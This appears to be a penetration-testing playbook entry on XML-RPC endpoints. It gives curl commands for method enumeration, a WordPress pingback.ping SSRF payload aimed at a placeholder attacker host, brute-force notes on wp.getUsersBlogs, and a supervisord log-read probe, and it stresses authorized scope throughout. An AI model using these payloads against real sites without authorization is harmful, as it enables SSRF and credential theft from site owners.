---
service: xmlrpc
title: XML-RPC
ports: 80, 443, 8080, 8443, 602, 8834
aliases: xml-rpc, xmlrpc-beep, nessus-xmlrpc
---

# XML-RPC — quick wins

**When you see it:** a web app serving `/xmlrpc.php`, `/RPC2`, `/xmlrpc`, `/api/xmlrpc`,
or a bespoke path that accepts a `<methodCall>` document and replies with a
`<methodResponse>`. Most XML-RPC endpoints expose `system.listMethods`, giving you a free
inventory of the live attack surface.

> Authorized testing only. Triage is pure read: one `system.listMethods` call per path.
> Do not invoke discovered methods during triage.

## Triage (read-only)
```sh
# Common XML-RPC paths (dispatcher iterates these):
for p in /xmlrpc.php /xmlrpc /RPC2 /api/xmlrpc /openserver/xml-rpc.cgi /; do
    curl -skL --data-binary \
      '<?xml version="1.0"?><methodCall><methodName>system.listMethods</methodName><params/></methodCall>' \
      -H 'Content-Type: text/xml' "https://H$p"
done
```

## Quick wins

### WordPress /xmlrpc.php — pingback.ping SSRF
```sh
curl -sk --data-binary \
  '<?xml version="1.0"?><methodCall><methodName>pingback.ping</methodName>
   <params><param><value><string>http://ATT/test</string></value></param>
   <param><value><string>https://H/post-id</string></value></param></params></methodCall>' \
  -H 'Content-Type: text/xml' "https://H/xmlrpc.php"
```
*Why:* `pingback.ping` makes WordPress fetch the first URL server-side — trivial SSRF
primitive on any internet-exposed WordPress install with xmlrpc enabled. The dispatcher
flags the method name but does not send the payload; escalate only under engagement scope.

### WordPress wp.getUsersBlogs — credential-brute oracle
```sh
# listed methods include wp.getUsersBlogs → password-check with no rate limit baked in.
# Record the method existence only. Any actual bruteforce goes through creds flow with
# explicit sign-off (and usually `--write` style flag discipline).
```

### Supervisor — supervisor.readProcessStderrLog unauth read
```sh
# A supervisord HTTP interface with unauth XML-RPC lets an attacker read any
# configured process's stderr log — frequently a credentials-in-traceback oracle.
curl -sk --data-binary \
  '<?xml version="1.0"?><methodCall><methodName>supervisor.getAllProcessInfo</methodName><params/></methodCall>' \
  -H 'Content-Type: text/xml' "http://H:9001/RPC2"
```

### Nessus-xmlrpc (port 8834) — authenticated management
Nessus professional's XML-RPC endpoint always requires auth. Record the service presence
and move on — bruteforce only under engagement scope.

## Avoid (don't do during triage)
- No actual `pingback.ping` call with a controlled host — that leaves an SSRF probe entry.
- No `system.multicall` wrapping a credential list — treat as a write operation.
- No invocation of `supervisor.startProcessGroup` or any method whose name is a verb.
